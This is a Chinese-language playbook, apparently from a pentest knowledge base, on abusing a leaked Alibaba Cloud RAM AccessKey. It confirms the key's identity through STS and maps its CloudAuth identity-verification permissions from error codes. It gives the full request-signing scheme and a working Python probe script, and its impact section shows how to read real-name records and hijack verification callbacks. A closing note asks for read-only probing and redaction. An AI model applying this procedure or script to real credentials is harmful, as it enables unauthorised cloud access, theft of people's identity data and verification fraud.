# 阿里云 RAM 子账号 AccessKey 泄露 → CloudAuth 实人认证权限面测绘

## 0. 适用场景
从配置泄露 / 日志 / 前端 chunk / DB 页残留 / 备份文件里捡到一条形如 `LTAI...` 的
AccessKeyId + AccessKeySecret，但不知道：
- 它是否还活着；
- 属于主账号还是 RAM 子账号、Arn 是什么；
- 能调哪些产品（RAM 自身的 ListPoliciesForUser / ListAccessKeys 往往也被拒，无法自查询策略）。

本条目给一条「先定身份，再按服务逐个测，用错误码语义区分鉴权与业务参数」的流程。
本例最终命中：**RAM 子账号仅被授权 CloudAuth 实人认证**，可发起人脸核身流程、
读取该账号的实名认证记录与统计、进入认证场景配置的写入口。

## 1. 前置条件
- AccessKeyId / AccessKeySecret（长期密钥；若是 STS 临时凭据，额外需要 `SecurityToken` 并作为公共参数带上）。
- 能访问阿里云公网 API（`*.aliyuncs.com`，443）。
- 阿里云 RPC 签名 V1.0：
  - 公共参数：`Action`、`Version`、`Format=JSON`、`AccessKeyId`、`SignatureMethod=HMAC-SHA1`、
    `SignatureVersion=1.0`、`SignatureNonce`（每次唯一 UUID）、`Timestamp`（UTC，`%Y-%m-%dT%H:%M:%SZ`，与服务端偏差 ≤15 分钟）。
  - `StringToSign = HTTPMethod & percentEncode("/") & percentEncode(canonicalizedQueryString)`，
    参数按 key 字典序拼接。
  - `Signature = base64( HMAC-SHA1( AccessKeySecret + "&", StringToSign ) )`。
  - `percentEncode`：urlencode 后 `+`→`%20`、`*`→`%2A`、`%7E`→`~`。
  - GET 与 POST 都可；本例全部用 GET。

## 2. 第一步：定身份（唯一一条必做的验证）
```
GET https://sts.aliyuncs.com/?Action=GetCallerIdentity&Version=2015-04-01&Format=JSON
    &AccessKeyId=<AK>&SignatureMethod=HMAC-SHA1&SignatureVersion=1.0
    &SignatureNonce=<uuid>&Timestamp=<utc>&Signature=<sig>
```
判定成立（HTTP 200）：
```json
{"IdentityType":"RAMUser","AccountId":"<ACCOUNT_ID>",
 "PrincipalId":"<PRINCIPAL_ID>","Arn":"acs:ram::<ACCOUNT_ID>:user/<RAM_USER>"}
```
- `IdentityType=RAMUser` → 是子账号，权限受策略约束，含金量取决于策略。
- `IdentityType=Account` → 是主账号 AK，基本等同该云账号全权限。
- `Arn` 直接给出账号 ID 与用户名，可据此去公开情报/代码仓反查归属。

## 3. 第二步：按服务测绘权限面（CloudAuth 实人认证）
统一端点 `https://cloudauth.aliyuncs.com/`，`Version=2019-03-07`，`Format=JSON`。

| 目的 | Action | 参数 | 本例回显 | 结论 |
|---|---|---|---|---|
| 发起核身 | InitFaceVerify | 空参 | 400 `参数不能为空(outerOrderNo)` | **鉴权通过**，仅缺业务参数 |
| 读认证记录 | DescribeVerifyRecords | `PageSize=1&CurrentPage=1` | 200 `{"TotalCount":0,"RecordsList":[]}` | 有读取权限（账号内当前 0 条） |
| 读业务统计 | DescribeVerifyStatistics | `StartDate=20260101000000&EndDate=20261231235959&ServiceCode=ID_VERIFY` | 200 `ResultObject.Items[...]` | 服务已开通且可调用 |
| 写场景配置 | CreateVerifySetting | 空参 | 400 `BizType is mandatory for this action.` | **写入口鉴权通过**，缺 BizType |

字段说明：
- `outerOrderNo`：商户侧唯一订单号，字符串，用于幂等；补齐后即进入真实核身流程。
- `SceneId` / `BizType` / `ServiceCode`：认证场景标识；`ID_VERIFY` 为身份证二要素/实人认证。
- `StartDate`/`EndDate` 形如 `yyyyMMddHHmmss`，统计接口按日返回 `Items`。

**判据（最重要）**
- HTTP 200 → 鉴权通过且有权限。
- HTTP 400 + **业务参数**错误（`参数不能为空(xxx)`、`xxx is mandatory`、`InvalidParameter`）
  → **鉴权通过**，只是缺参数；权限点存在。
- HTTP 403 + `Forbidden.RAM` / `NoPermission` / `ImplicitDeny` / `NoPermissionType=ImplicitDeny`
  → 凭据有效、签名正确，但该 action 未授权。
- HTTP 404 + `InvalidAccessKeyId.NotFound` 或 400 + `SignatureDoesNotMatch`
  → 凭据/签名问题，与权限无关（先修签名再谈权限）。
- RAM 自身 `ListPoliciesForUser` / `ListAccessKeys` / `GetUser` 常见的 403 `NoPermission` 属正常：
  **子账号不允许自查询策略**，不要据此判定凭据无效，改走逐服务探测。

## 4. 第三步：对照面（证明权限被最小化，避免误报"全权限"）
同一 AK 对下列只读 action 各打一条即可：
- ECS `DescribeInstances` → 403 `Forbidden.RAM`；
- RDS `DescribeDBInstances`、VPC `DescribeVpcs`、SLB `DescribeLoadBalancers` → 同上；
- OSS `ListBuckets` → 403 `AccessDenied`（`oss:ListBuckets`，`ImplicitDeny`）；
- OSS 桶级 `ListObjects` → 若回 403 `The bucket you access does not belong to you.`，
  说明该桶**不属于此账号**（所有权问题），不能当作"桶可读但被拒"，两者语义不同。

## 5. 影响链（本例可达）
1. **发起人脸核身**：补 `outerOrderNo` + `SceneId`/`CertifyId` 等参数即可创建认证任务，
   消耗账号配额、产生真实核身请求；若 `SceneId` 指向生产场景，可将他人身份信息送入核身流程。
2. **读取实名认证记录**：`DescribeVerifyRecords` 分页翻取，返回姓名/证件号/认证结果/时间等
   个人敏感信息（本例账号内为 0 条，故实际外带量取决于该账号历史业务量）。
3. **修改场景配置**：`CreateVerifySetting` / 相关 Setting 接口可新建或改写认证场景（回调地址、
   业务类型），可被用于劫持认证回调或把认证流量导向攻击者控制的地址。
4. 与 OSS/ECS 无交叉 → 不能横向到存储或主机，价值集中在**个人数据读取**与**核身流程滥用**。

## 6. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| `SignatureDoesNotMatch` | StringToSign 编码错（空格用了 `+` 而非 `%20`；key 未排序；`/` 未编码为 `%2F`）；或用了 POST 但按 GET 签名 |
| `InvalidTimeStamp.Expired` | Timestamp 不是 UTC 或与本机偏差 >15 分钟 |
| `InvalidAccessKeyId.NotFound` | AK 拼错 / 已删除 / 属于另一环境 |
| `Throttling` | 短时间请求过多；串行 + ≥1s 间隔，每服务 1~2 条足够 |
| 所有 action 都 403 `ImplicitDeny` | 该子账号没有任何策略绑定（或只绑了自定义策略外的 deny），凭据有效但无利用面 |
| 401/403 但无 JSON | 走了需要 RegionId 的 endpoint 或中间有 WAF；换 `*.aliyuncs.com` 中心 endpoint 重试 |

## 7. 探测脚本（纯标准库，已实测签名可被阿里云接受）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""aliyun_rpc_probe.py — 用泄露的阿里云 AK/SK 探测 RAM 子账号真实权限面
RPC 签名 V1.0（HMAC-SHA1）。只做只读/空参探测，不落任何写操作。

用法:
  python3 aliyun_rpc_probe.py <AK_ID> <AK_SECRET> <endpoint> <Action> <Version> [k=v ...]
例:
  python3 aliyun_rpc_probe.py $AK $SK https://sts.aliyuncs.com GetCallerIdentity 2015-04-01
  python3 aliyun_rpc_probe.py $AK $SK https://cloudauth.aliyuncs.com InitFaceVerify 2019-03-07
  python3 aliyun_rpc_probe.py $AK $SK https://cloudauth.aliyuncs.com DescribeVerifyRecords 2019-03-07 PageSize=1 CurrentPage=1
"""
import sys, uuid, hmac, hashlib, base64, datetime
import urllib.parse, urllib.request, urllib.error, json

def pe(s):
    """阿里云 percentEncode: quote 后 + -> %20, * -> %2A, %7E -> ~"""
    s = urllib.parse.quote(str(s), safe="")
    return s.replace("+", "%20").replace("*", "%2A").replace("%7E", "~")

def sign(method, params, secret):
    q = "&".join("%s=%s" % (pe(k), pe(params[k])) for k in sorted(params))
    sts = "%s&%s&%s" % (method, pe("/"), pe(q))
    dig = hmac.new((secret + "&").encode(), sts.encode(), hashlib.sha1).digest()
    return base64.b64encode(dig).decode()

def call(ak, sk, endpoint, action, version, extra=None, method="GET",
         token=None, timeout=20):
    p = {
        "Action": action,
        "Version": version,
        "Format": "JSON",
        "AccessKeyId": ak,
        "SignatureMethod": "HMAC-SHA1",
        "SignatureVersion": "1.0",
        "SignatureNonce": str(uuid.uuid4()),
        "Timestamp": datetime.datetime.now(datetime.timezone.utc)
                              .strftime("%Y-%m-%dT%H:%M:%SZ"),
    }
    if extra:
        p.update({k: str(v) for k, v in extra.items()})
    if token:                       # 仅 STS 临时凭据需要
        p["SecurityToken"] = token
    p["Signature"] = sign(method, p, sk)
    url = endpoint + "?" + "&".join("%s=%s" % (pe(k), pe(p[k])) for k in p)
    req = urllib.request.Request(url, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

if __name__ == "__main__":
    if len(sys.argv) < 6:
        print(__doc__); sys.exit(1)
    ak, sk, endpoint, action, version = sys.argv[1:6]
    extra = dict(a.split("=", 1) for a in sys.argv[6:] if "=" in a)
    code, body = call(ak, sk, endpoint, action, version, extra)
    print("HTTP", code)
    try:
        print(json.dumps(json.loads(body), ensure_ascii=False, indent=2))
    except Exception:
        print(body)
```
自检：用不存在的 AK 调用会得到
`HTTP 404 {"Code":"InvalidAccessKeyId.NotFound","Message":"Specified access key is not found."}`，
说明签名与时间戳格式被服务端接受（不是 `SignatureDoesNotMatch`）。

## 8. 取证与纪律
- 只发只读/空参请求；不实际创建核身任务、不写场景配置（`InitFaceVerify`/`CreateVerifySetting`
  仅用空参验证鉴权，出现业务参数错误即收手）。
- `DescribeVerifyRecords` 返回的是真实个人敏感信息，报告中只写 TotalCount 与字段结构，
  不外带姓名/证件号原值。
- 凭据原值、账号 ID、RAM 用户名在报告与知识库中一律脱敏。
